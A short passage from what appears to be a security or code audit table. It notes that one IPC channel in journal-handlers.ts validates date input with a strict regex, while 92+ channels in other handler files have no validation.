| `date.test(/^\d{4}-\d{2}-\d{2}$/)` | `journal-handlers.ts` (1 channel: `journal:load-archive`) | YES -- strict format validation |
| No validation | All other handler files (92+ channels) | NO |
